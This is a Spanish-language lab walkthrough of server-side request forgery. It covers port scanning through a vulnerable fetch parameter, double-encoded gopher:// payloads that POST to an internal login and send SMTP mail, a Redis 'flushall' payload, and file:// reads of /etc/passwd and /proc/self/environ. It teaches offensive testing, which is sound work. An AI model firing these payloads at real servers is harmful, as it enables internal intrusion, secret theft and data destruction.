

SSRF (Server-Side Request Forgery) es una vulnerabilidad que permite a un atacante manipular una aplicación web para que envíe solicitudes desde el servidor hacia recursos internos que no deberían ser accesibles desde el exterior. Básicamente, el servidor hace el trabajo sucio por ti — le dices a dónde ir y va, sin que el firewall se dé cuenta porque la solicitud se origina desde dentro. Con esto, un atacante puede alcanzar sistemas internos, evadir firewalls y extraer información sensible que de otra forma estaría bloqueada.


En el siguiente diagrama podemos ver claramente ambos flujos de ataque. Del lado azul, un usuario normal envía una solicitud a la aplicación web y el servidor la procesa normalmente — un flujo completamente legítimo. Del lado rojo, el atacante aprovecha un formulario en la aplicación para inyectar una URL maliciosa, y en lugar de que el servidor la rechace, la procesa y comienza a hacer solicitudes hacia servidores internos — bases de datos, servicios en la nube, archivos protegidos — todo lo que normalmente estaría fuera de alcance. El firewall no lo detecta porque la solicitud no viene del exterior, viene del propio servidor.

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf.png" style="max-width:100%; border-radius:8px;">


Cuando una aplicación web acepta URLs directamente del usuario sin validarlas, el atacante puede hacer más que simplemente apuntar a hosts internos — también puede manipular el **esquema del protocolo** para lograr resultados completamente distintos dependiendo de lo que el servidor soporte. Estos son los más utilizados en explotación real:

**`http://` y `https://`**  
El más básico. Se usa para hacer que el servidor envíe solicitudes a endpoints internos que no son alcanzables desde el exterior, evadir WAFs, o acceder a servicios como el endpoint de metadatos de AWS (`http://169.254.169.254`).

**`file://`**  
Le indica al servidor que lea un archivo local en lugar de hacer una solicitud de red. Esto convierte un SSRF básico en un LFI. Ejemplos reales:

```
file:///etc/passwd
file:///proc/self/environ
```

**`gopher://`**  
El más potente y del que menos se habla. Permite enviar bytes arbitrarios a cualquier servicio — se usa para realizar solicitudes HTTP POST, comunicarse con Redis, MySQL, SMTP, memcached, lo que sea que esté corriendo internamente. Ejemplo real contra Redis:

```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall
```

### Identificando la Vulnerabilidad SSRF

Observamos que la aplicación web incluye una funcionalidad de obtención remota de documentos, que acepta una URL proporcionada por el usuario a través del parámetro `GET /fetch?url=`. Esto llamó inmediatamente nuestra atención como un posible punto de entrada de SSRF, ya que parece ser el servidor quien inicia la solicitud saliente y no el navegador del cliente.

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf2.png" style="max-width:100%; border-radius:8px;">

Para confirmarlo, levantamos un servidor HTTP local usando el servidor integrado de Python o cualquier equivalente, y proporcionamos su dirección como valor del parámetro `url`:


```bash
python3 -m http.server 9001
```

Al enviar la solicitud, observamos una conexión entrante en los logs de nuestro servidor originada desde la IP del backend de la aplicación, confirmando que es el servidor —no el navegador— quien realiza la solicitud. Esto valida la vulnerabilidad SSRF.

```
Serving HTTP on 0.0.0.0 port 9001 (http://0.0.0.0:9001/) ...
172.20.0.3 - - [03/Sep/2026 22:36:47] "GET /test.pdf HTTP/1.1" 200 -
```


Interceptando la solicitud con Burp Suite, enviamos una solicitud al servidor interno en `127.0.0.1` apuntando a `index.php`. El servidor respondió con el código fuente completo del archivo, confirmando que se trata de un **SSRF no ciego (non-blind)** — la aplicación nos devuelve la respuesta directamente, lo que significa que podemos leer la salida de cada solicitud interna que realicemos.

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf3.png" style="max-width:100%; border-radius:8px;">


### Enumeración del Sistema

Ahora que confirmamos que el SSRF es no ciego, aprovechamos la vulnerabilidad para enumerar puertos internos y recopilar información sobre los servicios que corren en el sistema objetivo. Iterando por puertos comunes a través del parámetro `url`, podemos determinar cuáles están abiertos según si el servidor devuelve una respuesta válida o un error de conexión.

Para automatizar este proceso, usamos **ffuf** y generamos una lista de puertos con `seq`:

```bash
# generamos los puertos
seq 1 10000 > ports.txt

# enumeramos los puertos  
ffuf -ic -c -w ./ports.txt -u "http://172.20.0.3/fetch?url=http://127.0.0.1:FUZZ/"  -fl 46  -mc 200
```

Los puertos abiertos devuelven una respuesta HTTP válida. Los puertos cerrados devuelven un error de conexión o son filtrados por el tamaño de la respuesta — esa diferencia es lo que nos permite mapear la superficie de ataque interna sin tocar la red directamente en ningún momento.


```
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0
________________________________________________

 :: Method           : GET
 :: URL              : http://172.20.0.3/fetch?url=http://127.0.0.1:FUZZ/
 :: Wordlist         : FUZZ: /home/bda/Desktop/lab/ssrf-lab/ports.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200
 :: Filter           : Response lines: 46
________________________________________________

80                      [Status: 200, Size: 5563, Words: 1030, Lines: 92, Duration: 210ms]
3000                    [Status: 200, Size: 3066, Words: 556, Lines: 54, Duration: 105ms]
8080                    [Status: 200, Size: 4321, Words: 644, Lines: 79, Duration: 115ms]
```


Ahora que identificamos los puertos abiertos, procedemos a enumerar cada uno. Accediendo al puerto 3000 a través de la vulnerabilidad SSRF, el servidor devuelve un panel de inicio de sesión interno perteneciente al PayTrack Internal Payment Panel. La página contiene un formulario HTML que envía una solicitud `POST` a `/internal/login` con un parámetro `password`:

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf4.png" style="max-width:100%; border-radius:8px;">

Este endpoint no es alcanzable desde internet — solo es accesible a través de la vulnerabilidad SSRF. Dado que el formulario de login requiere una solicitud `POST`, no podemos interactuar con él usando


##### **1. Protocolo Gopher - Construcción Manual del Payload**

Para interactuar con el endpoint de login interno en el puerto 3000, no podemos usar el esquema `http://` ya que solo soporta solicitudes GET. En su lugar, usamos el protocolo `gopher://`, que nos permite enviar bytes arbitrarios directamente a un socket TCP — incluyendo una solicitud HTTP POST completamente construida.

El proceso requiere doble codificación URL porque el payload atraviesa dos capas: primero el parámetro `url` de la aplicación web, y luego el propio socket gopher.

**Paso 1 — La solicitud POST original:**

```
POST /internal/login HTTP/1.1
Host: 127.0.0.1:3000
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

password=admin
```

**Paso 2 — Primera codificación URL** (los espacios se convierten en `%20`, los saltos de línea en `%0D%0A`):

```
POST%20/internal/login%20HTTP/1.1%0D%0AHost:%20127.0.0.1:3000%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0AContent-Length:%2014%0D%0A%0D%0Apassword%3Dadmin
```

Luego añadimos el prefijo gopher y el selector:

```
gopher://127.0.0.1:3000/_POST%20/internal/login%20HTTP/1.1%0D%0AHost:%20127.0.0.1:3000%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0AContent-Length:%2014%0D%0A%0D%0Apassword%3Dadmin
```

**Paso 3 — Segunda codificación URL** (cada `%` se convierte en `%25`, ya que el propio parámetro `url` se codifica al enviarse):

```
gopher%3A%2F%2F127.0.0.1%3A3000%2F_POST%2520%2Finternal%2Flogin%2520HTTP%2F1.1%250D%250AHost%3A%2520127.0.0.1%3A3000%250D%250AContent-Type%3A%2520application%2Fx-www-form-urlencoded%250D%250AContent-Length%3A%252014%250D%250A%250D%250Apassword%253Dadmin
```

La doble codificación es necesaria para evitar un error de URL malformada — si solo se aplica una codificación, la aplicación web decodifica el payload antes de pasarlo al socket, rompiendo la estructura HTTP y causando un `400 Bad Request`.****

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf5.png" style="max-width:100%; border-radius:8px;">


##### **2. Gopherus — Generación Automática de Payloads**

Para evitar el tedioso proceso manual de codificación URL, podemos usar [Gopherus](https://github.com/tarunkant/Gopherus), una herramienta que genera automáticamente URLs gopher válidas. Requiere Python 2 con pip instalado.

La herramienta soporta los siguientes servicios:

```
mysql, postgresql, fastcgi, redis, smtp, zabbix,
pymemcache, rbmemcache, phpmemcache, dmpmemcache
```

Cabe destacar que Gopherus no soporta endpoints HTTP genéricos — está diseñada específicamente para servicios y protocolos de backend. Para endpoints internos basados en HTTP como nuestro panel de login, se requiere el método manual explicado anteriormente.

Para demostrar Gopherus, generamos un payload gopher dirigido a un servidor SMTP interno, simulando un correo enviado desde la máquina objetivo:


```bash
python2 gopherus.py --exploit smtp
```

```
python2 gopherus.py --exploit smtp


  ________              .__
 /  _____/  ____ ______ |  |__   ___________ __ __  ______
/   \  ___ /  _ \\____ \|  |  \_/ __ \_  __ \  |  \/  ___/
\    \_\  (  <_> )  |_> >   Y  \  ___/|  | \/  |  /\___ \
 \______  /\____/|   __/|___|  /\___  >__|  |____//____  >
        \/       |__|        \/     \/                 \/

		author: $_SpyD3r_$


Give Details to send mail: 

Mail from :  user_attacker@admin.com
Mail To :  admin@admin.com
Subject :  Hello Admin!
Message :  Hi!

Your gopher link is ready to send Mail: 

gopher://127.0.0.1:25/_MAIL%20FROM:user_attacker%40admin.com%0ARCPT%20To:admin%40admin.com%0ADATA%0AFrom:user_attacker%40admin.com%0ASubject:Hello%20Admin%21%0AMessage:Hi%21%0A.

-----------Made-by-SpyD3r-----------
```

Este payload, al suministrarse al parámetro `url` vulnerable, hace que el servidor envíe un correo a través del servicio SMTP interno — sin ningún acceso directo a él desde el exterior.

### **Local File Inclusion a través de SSRF**

Dado que la aplicación acepta URLs proporcionadas por el usuario sin validar el esquema, podemos abusar del protocolo `file://` para leer archivos locales directamente del sistema de archivos del servidor. En lugar de apuntar a un endpoint HTTP, proporcionamos una ruta de archivo local:

```
GET /test-webhook?url=file:///etc/passwd HTTP/1.1
Host: 172.22.0.2
```

El servidor procesa la solicitud y devuelve el contenido de `/etc/passwd` directamente en la respuesta — confirmando que el SSRF puede encadenarse a un Local File Inclusion (LFI):

<img src="/budahacksecurity/uploads/md_images/ssrf/ssrf6.png" style="max-width:100%; border-radius:8px;">

Desde aquí podemos leer cualquier archivo al que el proceso del servidor tenga acceso:

```
file:///etc/passwd
file:///app/web.py
file:///etc/environment
file:///proc/self/environ
```
